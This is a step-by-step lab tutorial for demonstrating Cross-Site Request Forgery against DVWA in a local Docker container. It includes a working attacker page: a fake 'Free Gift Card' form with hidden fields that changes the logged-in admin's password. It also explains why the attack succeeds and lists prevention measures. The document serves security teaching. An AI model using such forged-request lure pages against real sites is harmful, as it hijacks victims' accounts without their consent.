# 🔐 Cross-Site Request Forgery (CSRF) Using Docker DVWA

## Introduction

**Cross-Site Request Forgery (CSRF)** is a web vulnerability in which an attacker tricks a logged-in user into performing an unwanted action on a website.

In this practical, we use **DVWA (Damn Vulnerable Web Application)** running inside Docker.

The demo shows how a malicious webpage can change the DVWA admin password when the admin is already logged in.

> [!WARNING]
> Perform this practical only on DVWA or another authorized laboratory system.

---

## ⚖️ Legal Disclaimer

This practical is strictly for educational and ethical purposes.

Only use these techniques on:

- Your own system
- DVWA
- Authorized cybersecurity labs
- Systems for which you have explicit permission

Unauthorized security testing is illegal.

---

## 01) Install Docker

Update the system:

```bash
sudo apt update
```

Install Docker:

```bash
sudo apt install docker.io -y
```

Start and enable Docker:

```bash
sudo systemctl enable --now docker
```

Check Docker:

```bash
docker --version
```

---

## 02) Pull the DVWA Docker Image

```bash
sudo docker pull vulnerables/web-dvwa
```

---

## 03) Start DVWA Using Docker

Run DVWA:

```bash
sudo docker run --rm -it -p 8000:80 vulnerables/web-dvwa
```

Open DVWA in the browser:

```text
http://localhost:8000
```

> [!NOTE]
> Keep the terminal running while using DVWA. Pressing `Ctrl + C` stops the container.

---

## 04) Setup the DVWA Database

Open:

```text
http://localhost:8000/setup.php
```

Click:

```text
Create / Reset Database
```

---

## 05) Login to DVWA

Use the default credentials:

| Field | Value |
|---|---|
| Username | `admin` |
| Password | `password` |

---

## 06) Set Security Level to Low

1. Open **DVWA Security**.
2. Select **Low**.
3. Click **Submit**.

> [!WARNING]
> The Low security level is intentionally insecure and should only be used inside the local lab.

---

## 07) Open the CSRF Vulnerability Page

From the DVWA menu, open:

```text
CSRF
```

Direct URL:

```text
http://localhost:8000/vulnerabilities/csrf/
```

The password change form uses these parameters:

| Parameter | Purpose |
|---|---|
| `password_new` | New password |
| `password_conf` | Confirm new password |
| `Change` | Submit button value |

---

## 08) Create the Attacker Page

Create a new file:

```bash
nano index.html
```

Paste the following HTML:

```html
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <title>Free Gift Card</title>
</head>
<body>

    <h2>Free Gift Card 😍 Click to Claim</h2>

    <form action="http://localhost:8000/vulnerabilities/csrf/" method="GET">
        <input type="hidden" name="password_new" value="hackedbyme">
        <input type="hidden" name="password_conf" value="hackedbyme">
        <input type="hidden" name="Change" value="Change">

        <input type="submit" value="Claim Gift">
    </form>

</body>
</html>
```

Save the file:

```text
Ctrl + O
Enter
Ctrl + X
```

---

## 09) Start a Local Web Server

Open a new terminal in the folder containing `index.html`.

Run:

```bash
python3 -m http.server 8081
```

For Windows, you can use:

```bash
python -m http.server 8081
```

Open the attacker page:

```text
http://localhost:8081
```

---

## 10) Perform the CSRF Attack

Follow these steps:

1. Stay logged in to DVWA as `admin`.
2. Keep the DVWA security level set to **Low**.
3. Open the attacker page:

```text
http://localhost:8081
```

4. Click:

```text
Claim Gift
```

The browser sends this request to DVWA:

```text
http://localhost:8000/vulnerabilities/csrf/?password_new=hackedbyme&password_conf=hackedbyme&Change=Change
```

Because the admin is already logged in, the browser automatically sends the DVWA session cookie.

DVWA accepts the request and changes the password.

---

## 11) Proof of Attack

Logout from DVWA.

Login again using:

| Field | Value |
|---|---|
| Username | `admin` |
| Password | `hackedbyme` |

If the login is successful, the CSRF practical worked correctly.

```text
CSRF attack successful
```

---

## 12) Why the Attack Works

The attack works because:

- The victim is already logged in to DVWA.
- The browser automatically sends the session cookie.
- DVWA Low security does not use a CSRF token.
- DVWA does not properly verify where the request came from.
- The password change action is performed using a simple request.

---

## 13) Request Parameters

The attacker page sends the following parameters:

```text
password_new=hackedbyme
password_conf=hackedbyme
Change=Change
```

These values are hidden inside the form:

```html
<input type="hidden" name="password_new" value="hackedbyme">
<input type="hidden" name="password_conf" value="hackedbyme">
<input type="hidden" name="Change" value="Change">
```

The victim only sees the **Claim Gift** button.

---

## 14) Observation Table

| Step | Observation |
|---|---|
| Login to DVWA | Admin session is active |
| Open attacker page | Fake gift page is displayed |
| Click Claim Gift | Browser sends a password-change request |
| DVWA receives request | Session cookie is included automatically |
| Logout and login again | New password `hackedbyme` works |

---

## 15) Result

DVWA was successfully run using Docker on port `8000`.

A basic CSRF attack was demonstrated using a malicious HTML form.

The logged-in admin was tricked into sending an unwanted password-change request.

The admin password changed from:

```text
password
```

to:

```text
hackedbyme
```

This practical shows that sensitive actions must be protected using CSRF tokens and proper request validation.

---

## 16) CSRF Prevention

### 1. CSRF Token

Generate a unique token for every user session or sensitive form.

```html
<input type="hidden" name="csrf_token" value="random-secret-token">
```

The server must verify the token before processing the request.

### 2. SameSite Cookies

Use the `SameSite` cookie attribute:

```text
SameSite=Lax
```

or:

```text
SameSite=Strict
```

### 3. Verify Origin or Referer Header

The server can check whether the request came from an approved website.

### 4. Re-authentication

Ask the user to enter the current password before changing sensitive account details.

### 5. Avoid Sensitive Actions Using GET

Sensitive operations should not use GET requests.

Use:

```http
POST
```

instead of:

```http
GET
```

> [!NOTE]
> Using POST alone does not completely prevent CSRF. A CSRF token is still required.

---

## 17) Reset the DVWA Password

Open:

```text
http://localhost:8000/setup.php
```

Click:

```text
Create / Reset Database
```

The default credentials become:

| Field | Value |
|---|---|
| Username | `admin` |
| Password | `password` |

---

## 18) Stop the Local Python Server

In the terminal running the Python server, press:

```text
Ctrl + C
```

---

## 19) Stop the DVWA Container

If DVWA is running interactively, press:

```text
Ctrl + C
```

---

## 20) Quick Glossary

| Term | Meaning |
|---|---|
| **CSRF** | Cross-Site Request Forgery |
| **Victim** | Logged-in user who is tricked into sending the request |
| **Attacker Page** | Malicious webpage containing the forged request |
| **Session Cookie** | Cookie used to identify the logged-in user |
| **CSRF Token** | Secret value used to verify that the request is genuine |
| **GET Request** | Request in which parameters are normally included in the URL |
| **POST Request** | Request in which data is normally sent in the request body |
| **SameSite** | Cookie setting that restricts some cross-site cookie usage |
| **Origin** | Website address from which the request was sent |
| **DVWA** | Intentionally vulnerable web application used for training |

---

## Final Reminder

Use this practical only inside DVWA or another authorized cybersecurity lab.

Never attempt CSRF attacks on real websites without explicit permission.
